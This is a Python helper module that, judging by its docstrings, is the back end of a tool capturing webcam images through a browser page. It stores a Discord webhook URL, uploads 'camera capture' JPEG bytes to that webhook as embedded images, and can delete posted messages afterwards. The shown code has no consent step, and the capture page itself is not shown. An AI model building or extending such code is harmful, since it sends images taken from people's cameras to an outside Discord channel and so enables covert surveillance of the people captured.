import json
import requests
import socket
import os
import re
import sys

DISCORD_WEBHOOK_FILE_NAME = "dwebhook.js"

if sys.stdout.isatty():
    R = '\033[31m'  # Red
    G = '\033[32m'  # Green
    C = '\033[36m'  # Cyan
    W = '\033[0m'   # Reset
    Y = '\033[33m'  # Yellow
    M = '\033[35m'  # Magenta
    B = '\033[34m'  # Blue
else:
    R = G = C = W = Y = M = B = ''

def get_file_data(file_path):
    """
    gets the file data
    :param file_path: the path to the file you want to read
    :return: the file data as plain text
    """
    with open(file_path, 'r') as open_file:
        return open_file.read()


def _wait_url(webhook: str) -> str:
    """Ask Discord to return the created message (needed for unsend/history)."""
    sep = "&" if "?" in webhook else "?"
    return webhook + sep + "wait=true"


def update_webhook(webhook: str, webhook_data: dict):
    """
    will send a post request to the given webhook
    :param webhook: the webhook you want to update
    :return: response object (Discord returns the message when wait=true)
    """
    request_payload = json.dumps(webhook_data)
    headers = {'Content-Type': 'application/json'}
    return requests.request("POST", _wait_url(webhook), headers=headers,
                            data=request_payload, timeout=10)


def unsend_webhook_message(webhook: str, message_id: str):
    """Delete a message that was posted by this webhook (Discord 'unsend')."""
    url = '%s/messages/%s' % (webhook.rstrip('/'), message_id)
    return requests.delete(url, timeout=10)


def send_webhook_image(webhook: str, image_data: bytes, filename: str):
    """Send camera bytes to Discord as an inline image (not a 'blob' file).

    Discord only previews an attachment as an image when the multipart part has
    an image/* MIME type AND the embed points at it with attachment://<name>.
    Browsers name canvas Blobs "blob" (no extension), so callers must always
    pass a generated .jpeg filename here.
    """
    payload = {
        "embeds": [
            {
                "title": "Camera capture",
                "image": {"url": f"attachment://{filename}"},
            }
        ]
    }
    return requests.post(
        _wait_url(webhook),
        data={"payload_json": json.dumps(payload)},
        files={"file": (filename, image_data, "image/jpeg")},
        timeout=10,
    )


def check_and_get_webhook_url(folder_name):
    file_path = os.path.join(folder_name, DISCORD_WEBHOOK_FILE_NAME)

    # Regular expression to match valid Discord webhook URLs
    webhook_regex = re.compile(
    r'^https://(discord(app)?\.com)/api(/v\d+)?/webhooks/\d+/[A-Za-z0-9_-]+/?$')
    

    def is_valid_webhook(url):
        return webhook_regex.match(url) is not None

    def get_valid_webhook():
        while True:
            print(f'\n{B}[+] {C}Enter Discord Webhook URL:{W}')
            dwebhook_input = input().strip()
            if is_valid_webhook(dwebhook_input):
                with open(file_path, 'w') as file:
                    file.write(dwebhook_input)
                return dwebhook_input
            else:
                print(f"{R}Invalid webhook. Please enter a valid Discord webhook URL.{W}")

    if not os.path.exists(file_path):
        return get_valid_webhook()
    else:
        with open(file_path, 'r') as file:
            webhook_url = file.read().strip()
            if is_valid_webhook(webhook_url):
                return webhook_url
            else:
                print(f"{R}Invalid webhook URL found in file. Please enter a valid Discord webhook URL.{W}")
                return get_valid_webhook()

